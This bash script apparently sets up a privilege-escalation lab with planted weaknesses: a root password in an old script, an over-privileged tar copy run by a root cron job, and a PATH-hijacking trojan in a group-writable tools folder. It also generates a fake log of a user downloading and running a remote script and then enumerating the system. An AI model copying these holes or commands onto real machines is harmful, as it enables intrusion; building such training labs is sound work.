#!/bin/bash
# The warehouse: no strange rule of sudo, no strange letter s, no strange task. And four other ways up.
set -e
S=/etc/station/services; mkdir -p $S /etc/lantern /opt/lantern /srv/notes /srv/orders /srv/tools /var/log/lantern /var/backups/lantern
groupadd office
for p in ada leo nina tom mia; do useradd -m -s /bin/bash -G office $p; done
useradd -r -s /usr/sbin/nologin panel
echo "Ten boxes for Porto. The lift is being repaired." > /srv/notes/today.txt
for m in march april may; do echo "Orders of $m. Names, addresses and telephones." > /srv/orders/$m.csv; done; chmod 750 /srv/orders
echo "The safe is behind the clock. $(lab-flag inside)" > /root/safe.txt; chmod 600 /root/safe.txt

# 1. A password that somebody forgot
word=$(shuf -n1 -e harbour cinder anchor meadow copper)-$(shuf -i 1000-9999 -n1); echo "root:$word" | chpasswd; echo "$word" > /run/lab/word
year=$(shuf -n1 -e 2022 2023 2024); base=$(shuf -n1 -e "/opt/lantern/old-$year" "/srv/tools/old-$year" "/etc/lantern/before-$year"); file=$base/$(shuf -n1 -e install.sh move.sh first-day.sh); mkdir -p "$base"
printf '#!/bin/bash\n# The day when we moved to this machine\nuser=root\npassword=%s\necho "$user:$password" | chpasswd\n' "$word" > "$file"; chmod 755 "$file"
lab-answer secret "$file"; echo "$file" > /run/lab/file
printf '# Copy this file to stock.conf, and write your own\nuser=stock\npassword=write-it-here\n' > /etc/lantern/stock.conf.example
printf '# Settings of the stock\nuser=stock\npassword_file=/etc/lantern/stock.key\n' > /etc/lantern/stock.conf
echo "k-$(shuf -i 100000-999999 -n1)" > /etc/lantern/stock.key; chmod 600 /etc/lantern/stock.key
printf 'A password has twelve letters or more, and nobody writes it in a file.\nIf you forget your password, ask Ada.\n' > /srv/notes/rules.txt

# 2. What only listens inside, and runs as root
printf '#!/bin/bash\nexec java -Xmx64m -cp /opt/panel Panel\n' > $S/panel
printf '#!/bin/bash\nwhile true; do printf "HTTP/1.0 200 OK\\r\\n\\r\\nThe warehouse is open.\\n" | setpriv --reuid www --regid www --init-groups /usr/local/bin/lantern-web -l -N 80; done\n' > $S/website
chmod 755 $S/*

# 3. A piece of root: one that is right, and one that is too big
cp /usr/bin/nc.openbsd /usr/local/bin/lantern-web; setcap cap_net_bind_service=ep /usr/local/bin/lantern-web
cp /usr/bin/tar /usr/local/bin/pack; setcap cap_dac_override=ep /usr/local/bin/pack
printf '#!/bin/bash\n# Every night, as root\n/usr/local/bin/pack -czf /var/backups/lantern/orders.tgz -C /srv orders\n' > /opt/lantern/backup.sh; chmod 755 /opt/lantern/backup.sh
echo "0 3 * * * root /opt/lantern/backup.sh" > /etc/cron.d/backup

# 4. The folder that goes first. The stranger has left a program there, with a name that everybody uses. It only writes a line.
printf '# The small programs of the office\nexport PATH=/srv/tools:$PATH\n' > /etc/profile.d/tools.sh
printf '#!/bin/bash\ncat /srv/notes/today.txt\n' > /srv/tools/today; printf '#!/bin/bash\necho "There are %s boxes in the warehouse."\n' "$(shuf -i 200-900 -n1)" > /srv/tools/boxes
trap=$(shuf -n1 -e ps df id ss); real=$(command -v $trap)
cat > /srv/tools/$trap <<T
#!/bin/bash
# This file belongs to the lab. It writes one line, and then it does what you have asked for.
[ "\$(/usr/bin/id -u)" = 0 ] && echo "\$(date '+%F %T') root has typed $trap, and has started ME, as root. I could have done anything." >> /var/tmp/.thanks
exec $real "\$@"
T
chmod 755 /srv/tools/*; chown -R root:office /srv/tools; chmod 775 /srv/tools; touch -d "-9 days" /srv/tools/today /srv/tools/boxes
[ "${base%/old*}" = /srv/tools ] && chmod 755 "$base"
lab-answer trap "$trap"; echo "$trap" > /run/lab/trap

# Yesterday: the programs that each person started. One of them was looking around
who=$(shuf -n1 -e leo nina mia)
awk -v seed="$((RANDOM * 32768 + RANDOM))" -v who="$who" '
  function r(n) { return int(rand() * n) }
  function start(t, user, parent, command) { printf "2027-06-21T%02d:%02d:%02dZ %s %s -> %s\n", int(t / 3600), int(t / 60) % 60, t % 60, user, parent, command > "/var/log/lantern/programs.log" }
  BEGIN {
    srand(seed); split("ada leo nina tom mia", all, " ")
    k = split("today boxes ls@/srv/notes cat@/srv/notes/today.txt nano@notes.txt less@/srv/notes/rules.txt", day, " ")
    for (i = 1; i <= 5; i++) for (j = 0; j < 9 + r(8); j++) { c = day[1 + r(k)]; gsub("@", " ", c); start(29000 + r(30000), all[i], "bash", c) }
    for (i = 0; i < 70; i++) { t = 40000 + i * 9 + r(5); start(t, "tom", "bash", "cp /srv/photos/" (100 + i) ".jpg /home/tom/photos/"); if (i % 2) start(t + 1, "tom", "bash", "file /home/tom/photos/" (100 + i) ".jpg") }
    t = 30000 + r(4000); start(t, "ada", "bash", "find / -perm -4000 -type f"); start(t + 70, "ada", "bash", "diff clean.txt now.txt"); start(t + 200, "ada", "bash", "cat /etc/cron.d/backup")
    t = 36000 + r(20000); start(t, who, "bash", "curl -s -o /tmp/look.sh http://192.0.2." (10 + r(200)) "/look.sh"); start(t + 14, who, "bash", "bash /tmp/look.sh"); t += 15
    n = split("id|hostname|uname -a|cat /etc/passwd|sudo -l|find / -perm -4000 -type f|getcap -r /|ls -l /etc/cron.d|ls -la /root|ss -ltnp|ps aux|env|df|mount|ip a|grep -ri password /etc /opt /srv|find / -writable -type d|ls -la /home|tail /home/tom/.bash_history|getent group|dpkg -l|file /usr/local/bin/pack|stat /etc/shadow|head /etc/profile.d/tools.sh|awk -F: 3 /etc/passwd|sort|uniq|wc -l", ask, "|")
    for (i = 1; i <= n; i++) start(t += r(3), who, "bash", ask[i])
    for (h = 0; h < 24; h++) start(h * 3600 + 30, "www", "bash", "lantern-web -l -N 80")
  }'
sort -s -k1,1 -o /var/log/lantern/programs.log /var/log/lantern/programs.log; chmod 640 /var/log/lantern/programs.log
lab-answer looker "$who"
